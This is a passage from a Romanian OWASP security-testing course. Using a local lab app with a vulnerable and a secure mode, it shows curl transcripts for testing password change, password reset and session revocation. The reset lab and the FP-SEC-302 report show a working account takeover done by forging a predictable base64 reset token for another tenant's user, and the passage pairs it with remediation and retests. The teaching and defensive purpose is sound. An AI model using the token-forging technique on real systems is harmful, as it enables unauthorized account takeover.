![Fig. 6 — Schimbarea parolei corectă: re-autentificare, politică, revocarea tuturor sesiunilor](/images/sessions/security-testing-owasp/sec_s3/fig06_password_change.png)
<span class="image-caption">**Fig. 6** — Schimbarea parolei corectă: re-autentificare, politică, revocarea tuturor sesiunilor:</span>

- **(1) Re-autentificare:** cererea trebuie să conțină **parola curentă** (sau un factor MFA). Fără ea, oricine are un token furat (un laptop deblocat, un XSS, un fișier HAR) poate prelua contul definitiv.
- **(2) Politica:** parola nouă trece prin aceleași reguli ca la înregistrare.
- **(3) Revocarea:** toate sesiunile existente ale utilizatorului (alte browsere, telefonul, token-ul pe care l-a furat atacatorul) devin invalide. În FinPulse securizat, fiecare utilizator are un contor `tokenVersion`; JWT-ul conține claim-ul `ver`, iar la schimbarea parolei contorul crește, deci orice token emis înainte este respins cu `Token revoked`.
- **(4) Notificare:** utilizatorul primește un email „parola ta a fost schimbată” (de verificat în inboxul de test).
- **Concluzia:** testul de schimbare a parolei are nevoie de **două sesiuni** deschise simultan: una din care schimbi parola și una pe care verifici că a murit.

::: info 🧪 Laborator FinPulse: schimbarea parolei, vulnerabil vs. securizat
Scriptul `s3_05_change_password.sh` deschide două sesiuni pentru Alice (`T1`, `T2`), încearcă patru schimbări de parolă din `T1` (fără parola curentă, cu parola curentă greșită, cu o parolă nouă slabă, corect), apoi verifică `T2` și login-ul cu parola veche și cu cea nouă.

```console
# CI 48085329303 · vulnerable · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ T1=$(login alice@alpha.finpulse.test 'Alpha#2026'); T2=$(login \
  alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"newPassword":"Alpha#2026-Rotated!"}'
{"message":"Password changed"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"currentPassword":"ghicit","newPassword":"Alpha#2026-Rotated!"}'
{"message":"Password changed"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"currentPassword":"Alpha#2026","newPassword":"Password123!"}'
{"message":"Password changed"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"currentPassword":"Alpha#2026","newPassword":"Alpha#2026-Rotated!"}'
{"message":"Password changed"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3000/api/v1/profile" -H "Authorization: Bearer $T2"
{"id":1001,"email":"alice@alpha.finpulse.test","displayName":"Alice Popescu","phone":"+4
0 700 000 101","role":"analyst","tenantId":"t-alpha","isVerified":true,"creditLimit":500
0}
HTTP 200

qa@finpulse-lab:~$ for pw in 'Alpha#2026' 'Alpha#2026-Rotated!'; do curl -s -o \
  /dev/null -w "login with $pw -> %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  "{\"email\":\"alice@alpha.finpulse.test\",\"password\":\"$pw\"}"; done
login with Alpha#2026 -> 401
login with Alpha#2026-Rotated! -> 200
```

Aceleași cereri pe modul securizat:

```console
# CI 48085329303 · secure · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ T1=$(login alice@alpha.finpulse.test 'Alpha#2026'); T2=$(login \
  alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"newPassword":"Alpha#2026-Rotated!"}'
{"error":"bad_request","message":"currentPassword and newPassword are required"}
HTTP 400

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"currentPassword":"ghicit","newPassword":"Alpha#2026-Rotated!"}'
{"error":"invalid_credentials","message":"Current password is incorrect"}
HTTP 400

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"currentPassword":"Alpha#2026","newPassword":"Password123!"}'
{"error":"weak_password","message":"Password must be at least 12 characters and not a co
mmonly used password"}
HTTP 400

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/change-password" -H \
  "Authorization: Bearer $T1" -H 'Content-Type: application/json' -d \
  '{"currentPassword":"Alpha#2026","newPassword":"Alpha#2026-Rotated!"}'
{"message":"Password changed. All sessions were signed out."}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" \
  "http://localhost:3001/api/v1/profile" -H "Authorization: Bearer $T2"
{"error":"unauthorized","message":"Token revoked"}
HTTP 401

qa@finpulse-lab:~$ for pw in 'Alpha#2026' 'Alpha#2026-Rotated!'; do curl -s -o \
  /dev/null -w "login with $pw -> %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  "{\"email\":\"alice@alpha.finpulse.test\",\"password\":\"$pw\"}"; done
login with Alpha#2026 -> 401
login with Alpha#2026-Rotated! -> 200
```

- **Fără parola curentă:** vulnerabil → `200 {"message":"Password changed"}`; parola chiar s-a schimbat. Securizat → `400 currentPassword and newPassword are required`.
- **Parola curentă greșită (`ghicit`):** vulnerabil → `200` (câmpul este ignorat complet); securizat → `400 {"error":"invalid_credentials","message":"Current password is incorrect"}`.
- **Parola nouă `Password123!`:** vulnerabil → `200` (nicio politică); securizat → `400 {"error":"weak_password",…}`.
- **Schimbarea corectă:** ambele → `200`, dar mesajul securizat spune explicit ce s-a întâmplat: `Password changed. All sessions were signed out.`
- **A doua sesiune (`T2`):** vulnerabil → `200` cu profilul Alicei: atacatorul care avea `T2` rămâne înăuntru. Securizat → `401 {"error":"unauthorized","message":"Token revoked"}`.
- **Login-ul:** în ambele moduri parola veche dă `401`, iar cea nouă `200`. Atenție la interpretare: în modul vulnerabil, parola „nouă” finală este tot `Alpha#2026-Rotated!` doar pentru că ultima cerere a suprascris-o; pe parcurs, contul a avut trei parole diferite, setate fără nicio dovadă.
:::

::: warning 🕵️ Ochiul de Tester: Nu uita „celelalte uși” spre aceeași acțiune
Aceleași trei controale trebuie să existe pe **toate** fluxurile care schimbă un factor de autentificare sau datele de recuperare: schimbarea adresei de email (adresa nouă devine canalul de resetare!), schimbarea numărului de telefon pentru SMS, dezactivarea MFA, generarea codurilor de recuperare, adăugarea unui passkey. Un atacator cu o sesiune furată nu schimbă parola dacă poate schimba direct emailul de recuperare și apoi să ceară o resetare. În matricea de testare, fiecare dintre aceste fluxuri primește un rând separat.
:::

## Capitolul 4: Resetarea parolei – ușa din spate a autentificării 📨

::: info 🧠 Perspectivă
Resetarea parolei este, prin definiție, o modalitate de a intra în cont **fără parolă**. Tot ce o protejează este un secret temporar (un link sau un cod) trimis pe un canal pe care, presupunem, doar proprietarul îl controlează. Dacă secretul este previzibil, reutilizabil, nu expiră sau apare și în răspunsul API-ului, resetarea devine cea mai scurtă cale spre orice cont.
:::

### 4.1 Anatomia unui flux de resetare sigur

![Fig. 7 — Fluxul de resetare: modul vulnerabil vs. modul securizat al FinPulse](/images/sessions/security-testing-owasp/sec_s3/fig07_reset_flow.png)
<span class="image-caption">**Fig. 7** — Fluxul de resetare: modul vulnerabil vs. modul securizat al FinPulse:</span>

- **Cererea** (`POST /api/v1/auth/forgot`): răspunsul este **identic** pentru un cont existent și pentru unul inexistent (`If the account exists, a reset link was sent`), altfel formularul devine un oracol de enumerare. Fiecare cerere nouă invalidează token-urile emise anterior: utilizatorul are cel mult **un** link valid.
- **Generarea:** token aleator din generatorul criptografic (în FinPulse securizat, 32 de octeți aleatori = 64 de caractere hex), nu derivat din date cunoscute (email, oră, id).
- **Stocarea:** serverul păstrează doar **hash-ul** token-ului (SHA-256), împreună cu utilizatorul, momentul expirării (15 minute) și un marcaj „folosit”. O copie a bazei de date nu dă token-uri utilizabile.
- **Livrarea:** **doar** pe canalul utilizatorului (emailul). În laborator, „emailul” ajunge în `GET /__lab/mailbox?to=<email>`; niciodată în răspunsul API.
- **Consumul** (`POST /api/v1/auth/reset`): token valid, nefolosit, neexpirat + parola nouă conformă politicii → parola se schimbă, token-ul devine „folosit”, toate celelalte token-uri de resetare ale utilizatorului sunt invalidate, iar toate sesiunile existente sunt revocate (`tokenVersion++`). Aceeași invalidare se face și la schimbarea parolei.
- În modul **vulnerabil**, token-ul este `base64("<email>:<minutul Unix>")`, este returnat în câmpul `debugToken`, nu expiră și poate fi folosit de oricâte ori; pentru un email inexistent, răspunsul este `404 User not found`.
- **Concluzia:** fiecare dintre cele cinci etape este un caz de test separat. Un singur „nu” este suficient pentru preluarea contului.

### 4.2 Laborator: resetarea parolei pas cu pas

::: info 🧪 Laborator FinPulse: resetarea parolei, vulnerabil vs. securizat
Scriptul `s3_06_reset.sh` cere resetarea pentru Alice și pentru un cont inexistent, decodează `debugToken`, **construiește de mână** un token pentru Bob (Org Beta) fără să aibă acces la emailul lui, încearcă să-l folosească, reutilizează token-ul Alicei de două ori, apoi citește inboxul laboratorului și verifică reutilizarea token-urilor din email.

```console
# CI 48085329303 · vulnerable · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/forgot" -H 'Content-Type: application/json' \
  -d '{"email":"alice@alpha.finpulse.test"}'
{"message":"Reset link sent","debugToken":"YWxpY2VAYWxwaGEuZmlucHVsc2UudGVzdDoyOTk0NTY4N
g=="}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/forgot" -H 'Content-Type: application/json' \
  -d '{"email":"nobody@alpha.finpulse.test"}'
{"error":"not_found","message":"User not found"}
HTTP 404

qa@finpulse-lab:~$ DEBUG=$(curl -s -X POST \
  "http://localhost:3000/api/v1/auth/forgot" -H 'Content-Type: application/json' \
  -d '{"email":"alice@alpha.finpulse.test"}' | sed -n \
  's/.*"debugToken":"\([^"]*\)".*/\1/p'); echo "debugToken=$DEBUG"; printf '%s' \
  "$DEBUG" | base64 -d; echo
debugToken=YWxpY2VAYWxwaGEuZmlucHVsc2UudGVzdDoyOTk0NTY4Ng==
alice@alpha.finpulse.test:29945686

qa@finpulse-lab:~$ FORGED=$(printf 'bob@beta.finpulse.test:0' | base64); echo \
  "$FORGED"
Ym9iQGJldGEuZmlucHVsc2UudGVzdDow

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$FORGED\",\"newPassword\":\"Hacked-in-QA-lab-1\"}"
{"message":"Password updated"}
HTTP 200

qa@finpulse-lab:~$ curl -s -o /dev/null -w \
  "login bob with the new password -> %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"bob@beta.finpulse.test","password":"Hacked-in-QA-lab-1"}'
login bob with the new password -> 200

qa@finpulse-lab:~$ for n in 1 2; do curl -s -w " -> HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$DEBUG\",\"newPassword\":\"Alpha#2026-Reuse-0$n\"}"; done
{"message":"Password updated"} -> HTTP 200
{"message":"Password updated"} -> HTTP 200

qa@finpulse-lab:~$ curl -s \
  "http://localhost:3000/__lab/mailbox?to=alice@alpha.finpulse.test" | sed -E \
  's/([0-9a-f]{8})[0-9a-f]{56}/\1…/g'; echo
{"to":"alice@alpha.finpulse.test","count":0,"messages":[]}

qa@finpulse-lab:~$ RT1=$(curl -s \
  "http://localhost:3000/__lab/mailbox?to=alice@alpha.finpulse.test" | grep -o \
  '"token":"[0-9a-f]\{64\}"' | head -n 1 | cut -d'"' -f4); RT2=$(curl -s \
  "http://localhost:3000/__lab/mailbox?to=alice@alpha.finpulse.test" | grep -o \
  '"token":"[0-9a-f]\{64\}"' | tail -n 1 | cut -d'"' -f4); echo \
  "RT1=${RT1:0:8}… RT2=${RT2:0:8}…"
RT1=… RT2=…

qa@finpulse-lab:~$ for n in 1 2; do curl -s -w " -> HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$RT2\",\"newPassword\":\"Alpha#2026-Reset-0$n\"}"; done
{"error":"invalid_token","message":"Reset token is invalid"} -> HTTP 400
{"error":"invalid_token","message":"Reset token is invalid"} -> HTTP 400

qa@finpulse-lab:~$ curl -s -w " -> HTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$RT1\",\"newPassword\":\"Alpha#2026-Reset-03\"}"
{"error":"invalid_token","message":"Reset token is invalid"} -> HTTP 400
```

Aceleași cereri pe modul securizat:

```console
# CI 48085329303 · secure · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/forgot" -H 'Content-Type: application/json' \
  -d '{"email":"alice@alpha.finpulse.test"}'
{"message":"If the account exists, a reset link was sent"}
HTTP 200

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/forgot" -H 'Content-Type: application/json' \
  -d '{"email":"nobody@alpha.finpulse.test"}'
{"message":"If the account exists, a reset link was sent"}
HTTP 200

qa@finpulse-lab:~$ DEBUG=$(curl -s -X POST \
  "http://localhost:3001/api/v1/auth/forgot" -H 'Content-Type: application/json' \
  -d '{"email":"alice@alpha.finpulse.test"}' | sed -n \
  's/.*"debugToken":"\([^"]*\)".*/\1/p'); echo "debugToken=$DEBUG"; printf '%s' \
  "$DEBUG" | base64 -d; echo
debugToken=


qa@finpulse-lab:~$ FORGED=$(printf 'bob@beta.finpulse.test:0' | base64); echo \
  "$FORGED"
Ym9iQGJldGEuZmlucHVsc2UudGVzdDow

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$FORGED\",\"newPassword\":\"Hacked-in-QA-lab-1\"}"
{"error":"invalid_token","message":"Reset token is invalid or expired"}
HTTP 400

qa@finpulse-lab:~$ curl -s -o /dev/null -w \
  "login bob with the new password -> %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"bob@beta.finpulse.test","password":"Hacked-in-QA-lab-1"}'
login bob with the new password -> 401

qa@finpulse-lab:~$ for n in 1 2; do curl -s -w " -> HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$DEBUG\",\"newPassword\":\"Alpha#2026-Reuse-0$n\"}"; done
{"error":"invalid_token","message":"Reset token is invalid or expired"} -> HTTP 400
{"error":"invalid_token","message":"Reset token is invalid or expired"} -> HTTP 400

qa@finpulse-lab:~$ curl -s \
  "http://localhost:3001/__lab/mailbox?to=alice@alpha.finpulse.test" | sed -E \
  's/([0-9a-f]{8})[0-9a-f]{56}/\1…/g'; echo
{"to":"alice@alpha.finpulse.test","count":2,"messages":[{"to":"alice@alpha.finpulse.test
","subject":"FinPulse – resetare parolă / password reset","token":"59bf3e95…","link":"/r
eset-password?token=59bf3e95…","sentAt":"2026-12-08T14:46:46.221Z"},{"to":"alice@alpha.f
inpulse.test","subject":"FinPulse – resetare parolă / password reset","token":"fb32253e…
","link":"/reset-password?token=fb32253e…","sentAt":"2026-12-08T14:46:46.237Z"}]}

qa@finpulse-lab:~$ RT1=$(curl -s \
  "http://localhost:3001/__lab/mailbox?to=alice@alpha.finpulse.test" | grep -o \
  '"token":"[0-9a-f]\{64\}"' | head -n 1 | cut -d'"' -f4); RT2=$(curl -s \
  "http://localhost:3001/__lab/mailbox?to=alice@alpha.finpulse.test" | grep -o \
  '"token":"[0-9a-f]\{64\}"' | tail -n 1 | cut -d'"' -f4); echo \
  "RT1=${RT1:0:8}… RT2=${RT2:0:8}…"
RT1=59bf3e95… RT2=fb32253e…

qa@finpulse-lab:~$ for n in 1 2; do curl -s -w " -> HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$RT2\",\"newPassword\":\"Alpha#2026-Reset-0$n\"}"; done
{"message":"Password updated"} -> HTTP 200
{"error":"invalid_token","message":"Reset token is invalid or expired"} -> HTTP 400

qa@finpulse-lab:~$ curl -s -w " -> HTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/reset" -H 'Content-Type: application/json' -d \
  "{\"token\":\"$RT1\",\"newPassword\":\"Alpha#2026-Reset-03\"}"
{"error":"invalid_token","message":"Reset token is invalid or expired"} -> HTTP 400
```

- **Răspunsul la `forgot`:** vulnerabil → `200 {"message":"Reset link sent","debugToken":"…"}` pentru Alice și `404 {"error":"not_found","message":"User not found"}` pentru contul inexistent (enumerare + token scăpat). Securizat → `200 {"message":"If the account exists, a reset link was sent"}` în ambele cazuri.
- **Decodarea:** `debugToken` decodat din Base64 dă `alice@alpha.finpulse.test:<număr>`; numărul este minutul Unix curent. Token-ul nu conține niciun secret.
- **Token-ul construit pentru Bob** (`base64("bob@beta.finpulse.test:0")`) este acceptat de modul vulnerabil: `200 {"message":"Password updated"}`, iar login-ul lui Bob cu parola aleasă de „atacator” reușește. Asta este o **preluare de cont fără nicio interacțiune cu victima**, între tenanți diferiți. Securizat → `400 {"error":"invalid_token","message":"Reset token is invalid or expired"}`, iar login-ul cu parola „nouă” dă `401`.
- **Reutilizarea:** în vulnerabil, același `debugToken` funcționează de două ori la rând (`200`, `200`). În securizat, bucla cu `debugToken` primește `400`, `400`: variabila este goală (`debugToken=`), pentru că token-ul nu mai apare în răspuns. Token-ul din al doilea email (`RT2`), folosit de două ori, dă `200`, apoi `400`: este de unică folosință.
- **Inboxul:** în vulnerabil este gol (`count: 0`, token-urile nu sunt trimise nicăieri, doar returnate), deci `RT1` și `RT2` sunt goale, iar ultimele trei cereri primesc `400 Reset token is invalid`: nu este o protecție, ci lipsa token-ului. În securizat conține **două** mesaje pentru Alice (am cerut resetarea de două ori), fiecare cu propriul token de 64 de caractere hex și link-ul `/reset-password?token=…`.
- **Ultima cerere (`RT1`, token-ul din primul email, după ce `RT2` a fost folosit):** în securizat răspunde `400 {"error":"invalid_token","message":"Reset token is invalid or expired"}`. Utilizatorul are cel mult un link valid: emiterea unui token nou le invalidează pe cele vechi, iar o resetare sau o schimbare de parolă le invalidează pe toate. Comportamentul este remedierea finding-ului FP-SEC-306 (caseta de mai jos).
:::

::: warning 🐞 Raport de vulnerabilitate QualiAdept
**FP-SEC-302 – Token-ul de resetare a parolei este previzibil (`base64(email:minut)`), este returnat în răspunsul API și poate fi reutilizat; oricine poate prelua orice cont**

| Câmp | Valoare |
|---|---|
| Clasificare | OWASP A07:2021 Identification and Authentication Failures / A07:2025 Authentication Failures · API2:2023 Broken Authentication · CWE-640 Weak Password Recovery Mechanism for Forgotten Password · CWE-330 Use of Insufficiently Random Values · WSTG-ATHN-09 · ASVS 5.0 V6 |
| Severitate | **9.3 Critical** · `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N` |
| Prioritate propusă | P0 – preluarea oricărui cont, inclusiv din alt tenant, fără cont propriu și fără interacțiunea victimei |
| Mediu | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000` |
| Conturi folosite | niciunul pentru atac; `tenantB_user` (bob@beta.finpulse.test) ca victimă |

**Pași de reproducere:**

1. `POST /api/v1/auth/forgot` cu `{"email":"alice@alpha.finpulse.test"}` → răspunsul conține `debugToken`; decodat din Base64 este `alice@alpha.finpulse.test:<minutul Unix>`.
2. Construiește local `base64("bob@beta.finpulse.test:0")` = `Ym9iQGJldGEuZmlucHVsc2UudGVzdDow`.
3. `POST /api/v1/auth/reset` cu `{"token":"Ym9iQGJldGEuZmlucHVsc2UudGVzdDow","newPassword":"Hacked-in-QA-lab-1"}` → `200 {"message":"Password updated"}`.
4. `POST /api/v1/auth/login` ca Bob cu parola `Hacked-in-QA-lab-1` → `200` + token.
5. Repetă pasul 3 cu același token → din nou `200` (token reutilizabil, fără expirare).

**Rezultat așteptat:** `forgot` răspunde identic pentru orice email și nu returnează token-ul; token-ul este aleator, stocat ca hash, de unică folosință, expiră în 15–30 de minute; un token inventat este respins cu `400`.

**Rezultat obținut:** token-ul este derivat din date publice, apare în răspuns, nu expiră, este reutilizabil; parola lui Bob a fost schimbată de un actor fără cont (dovezi: transcrierea `s3_06_reset` din 4.2, testele `forgot-password: same answer…` și `reset token is random, single-use` din `authentication.spec.ts`, eșuate în proiectul `vulnerable`).

**Impact:** preluarea oricărui cont al platformei, inclusiv a conturilor de administrator ale oricărui tenant, cu acces la toate datele financiare ale organizației; utilizatorul legitim este blocat afară.

**Recomandare de remediere:** token de 32 de octeți din CSPRNG (`crypto.randomBytes(32)`), stocat doar ca SHA-256, cu `userId`, expirare de 15 minute și marcaj de folosire; livrare exclusiv pe email; răspuns identic la `forgot`; la consum: politica de parole, marcarea token-ului ca folosit, invalidarea **tuturor** celorlalte token-uri de resetare ale utilizatorului și revocarea sesiunilor; limitarea ratei pe `forgot` și pe `reset`.

**Retest:** în `FINPULSE_MODE=secure`, token-ul inventat este respins (`400 Reset token is invalid or expired`), `forgot` răspunde generic, token-ul din email funcționează o singură dată → **remediat (verificat)**. Primul retest a scos la iveală un defect înrudit, FP-SEC-306 (token-urile mai vechi rămâneau valide), raportat separat, reparat în lab v4 și retestat cu succes (caseta de mai jos).
:::

> 💡 Știai că? Vectorul are `PR:N` (atacatorul nu are nevoie de niciun cont) și `UI:N` (victima nu face nimic). Dacă token-ul ar fi fost aleator, dar doar returnat în răspunsul API (fără să fie previzibil), atacul ar fi rămas identic ca impact: oricine cere resetarea pentru adresa victimei primește token-ul în răspuns. Previzibilitatea și expunerea sunt două defecte separate; raportează-le pe amândouă în aceeași fișă, ca pași distincți.

::: danger ⚖️ Doar pe medii autorizate
„Construirea” unui token pentru alt utilizator este, în afara laboratorului, exact definiția unui acces neautorizat. Pe un mediu de staging real testezi resetarea doar pe **conturile tale de test**, cu inboxuri de test (Mailpit, MailHog, un domeniu de test), și nu încerci niciodată să ghicești token-uri pentru conturi reale de colegi sau de clienți.
:::

::: warning 🕵️ Ochiul de Tester: FP-SEC-306, de la „găsit” la „retest trecut”
Ultima cerere a scriptului are o istorie și merită povestită, pentru că este exact ciclul de viață al unui finding real:

1. **Găsit.** La prima rulare a laboratorului în CI (run 48079511564, commit `327ac1c`), aceeași cerere cu `RT1` primea în modul securizat `{"message":"Password updated"} -> HTTP 200`: token-ul din primul email rămânea valid după ce parola fusese deja resetată cu al doilea.
2. **Raportat.** Finding-ul a intrat în registrul din 8.1 ca FP-SEC-306, **2.3 Low** (`AT:P`, `UI:P`: atacatorul ar avea nevoie de un email mai vechi al victimei), împreună cu un test Playwright care descria comportamentul corect și eșua pe build-ul „reparat”.
3. **Reparat.** Commit-ul `175f143` (lab v4) adaugă în `lab/src/routes/auth.js` funcția `invalidateResetTokens(userId)`, apelată la `POST /auth/forgot` (înainte de a salva token-ul nou, deci doar cel mai nou link este valid), la un `POST /auth/reset` reușit și la un `POST /auth/change-password` reușit (unde `tokenVersion++` revocă, ca înainte, și sesiunile). Modul vulnerabil a rămas neschimbat.
4. **Retest trecut.** Scriptul `s3_06_reset.sh`, **nemodificat**, se termină acum cu `400 Reset token is invalid or expired` (transcrierea de mai sus, run 48085329303). Cele trei teste FP-SEC-306 din `session-hardening.spec.ts` (8.3) trec în proiectul `secure` (security-gates, run 48085329083) și eșuează „așteptat” în proiectul `vulnerable` (vulnerable-demo, run 48085329363).

Regula de reținut: retestul folosește **aceeași** dovadă care a arătat defectul (același script, aceeași cerere), plus cel puțin un test nou pentru variantele pe care remedierea trebuia să le acopere (aici: un link nou emis fără resetare și schimbarea parolei).
:::

### 4.3 Codurile scurte (OTP, SMS) și link-urile magice

Multe aplicații mobile folosesc, în loc de link, un **cod de 6 cifre**. Spațiul de căutare este mic (un milion de valori), deci întreaga securitate se mută pe **limitarea încercărilor**: un număr mic de încercări per cod (3–5), după care codul este invalidat, plus o limită per cont și per IP, plus expirare scurtă. Incidentul Instagram din Bonus (B.2) arată ce se întâmplă când limita există doar per IP. Pentru „magic links” (login fără parolă prin email) se aplică aceleași reguli ca pentru resetare: aleator, de unică folosință, expirare scurtă și, ideal, legat de browserul din care a fost cerut.

## Capitolul 5: Ciclul de viață al sesiunii și cookie-ul `fp_session` 🍪

::: info 🧠 Perspectivă
O sesiune are o naștere (login), o viață (cereri autentificate, eventual reîmprospătare) și o moarte (logout, expirare, revocare). Testarea funcțională verifică de obicei doar nașterea: „după login ajung în dashboard”. Testarea de securitate verifică mai ales **moartea**: după logout, după schimbarea parolei, după inactivitate, sesiunea chiar nu mai valorează nimic, pe server, nu doar în browser?
:::

### 5.1 Cele cinci momente pe care le testezi

![Fig. 8 — Ciclul de viață al sesiunii și testul pentru fiecare tranziție](/images/sessions/security-testing-owasp/sec_s3/fig08_session_lifecycle.png)
<span class="image-caption">**Fig. 8** — Ciclul de viață al sesiunii și testul pentru fiecare tranziție:</span>

- **Creare (login):** se emite un identificator **nou** la fiecare autentificare (în FinPulse, un `jti` nou, de tip UUID). Dacă aplicația păstrează identificatorul primit înainte de login, este vulnerabilă la **fixarea sesiunii** (WSTG-SESS-03, CWE-384).
- **Utilizare:** fiecare cerere verifică token-ul (semnătură, expirare, revocare). Rolul și tenantul se citesc din baza de date, nu din token (Capitolul 6).
- **Expirare de inactivitate și expirare absolută:** token-ul de acces FinPulse trăiește 15 minute (`exp` = momentul emiterii + 900 de secunde, cookie `Max-Age=900`). Aplicațiile cu *refresh token* au și o durată absolută (de exemplu 8–12 ore pentru o aplicație financiară), după care se cere din nou parola.
- **Logout:** serverul **revocă** token-ul (în FinPulse securizat, `jti` intră pe o listă de revocare) și șterge cookie-ul. Ștergerea doar din browser nu este logout.
- **Evenimente de securitate:** schimbarea parolei, resetarea, dezactivarea contului, schimbarea rolului revocă toate sesiunile utilizatorului (`tokenVersion++`).
- **Concluzia:** pentru fiecare tranziție, testul are aceeași structură: capturezi credențialul **înainte**, declanșezi evenimentul, retrimiți credențialul **după** și aștepți `401`.

### 5.2 Cookie-ul de sesiune: fiecare atribut oprește un atac

![Fig. 9 — Anatomia header-ului Set-Cookie: atributul și atacul pe care îl oprește](/images/sessions/security-testing-owasp/sec_s3/fig09_cookie_anatomy.png)
<span class="image-caption">**Fig. 9** — Anatomia header-ului Set-Cookie: atributul și atacul pe care îl oprește:</span>

- **`HttpOnly`:** JavaScript-ul paginii nu poate citi cookie-ul (`document.cookie`). Un XSS (Sesiunea 6) nu mai poate fura sesiunea direct. CWE-1004.
- **`Secure`:** cookie-ul pleacă doar pe HTTPS. Browserele acceptă `Secure` și pe `http://localhost`, de aceea laboratorul îl poate folosi. CWE-614.
- **`SameSite=Lax`** (sau `Strict`): browserul nu trimite cookie-ul în cererile `POST` cross-site, deci prima linie de apărare împotriva CSRF (Sesiunea 6). CWE-1275.
- **`Max-Age` / `Expires`:** durata de viață în browser; scurtă pentru sesiuni privilegiate. Un cookie fără ele este un cookie de sesiune (dispare la închiderea browserului, dar browserele moderne restaurează adesea sesiunile).
- **`Path`, `Domain`:** cât de larg este trimis. Un `Domain=.finpulse.example` îl trimite tuturor subdomeniilor, inclusiv unuia vulnerabil; fără `Domain`, cookie-ul rămâne pe host-ul exact. Prefixul `__Host-` impune `Secure`, `Path=/` și lipsa lui `Domain`.
- **Concluzia:** în raport nu scrie „cookie nesecurizat”; scrie **care** atribut lipsește și **ce atac** permite lipsa lui.

> 💡 Știai că? Același principiu, „o pagină străină nu are voie să trimită cereri în numele tău”, se aplică și formularului de login (*login CSRF*: atacatorul te autentifică, fără să-ți dai seama, în contul **lui**, iar datele pe care le introduci ajung la el). În FinPulse securizat (lab v4), pagina `/login` setează cookie-ul `fp_csrf` (`HttpOnly; Secure; SameSite=Strict`) și pune token-ul în câmpul ascuns `csrf_token` al formularului; `login`, `forgot` și `reset` verifică token-ul când este trimis și îl cer obligatoriu pentru corpurile de tip formular. Un login form-encoded fără token primește `403` (transcrierea `s6_07_csrf_api.secure.txt`: `login form-encoded fără token -> HTTP 403`), iar clienții JSON din scripturile acestei sesiuni nu sunt afectați: o cerere JSON cross-origin ar avea nevoie de un preflight CORS, pe care lista de origini îl blochează. Detaliile, în Sesiunea 6.

::: info 🧪 Laborator FinPulse: cookie-ul și token-ul, vulnerabil vs. securizat
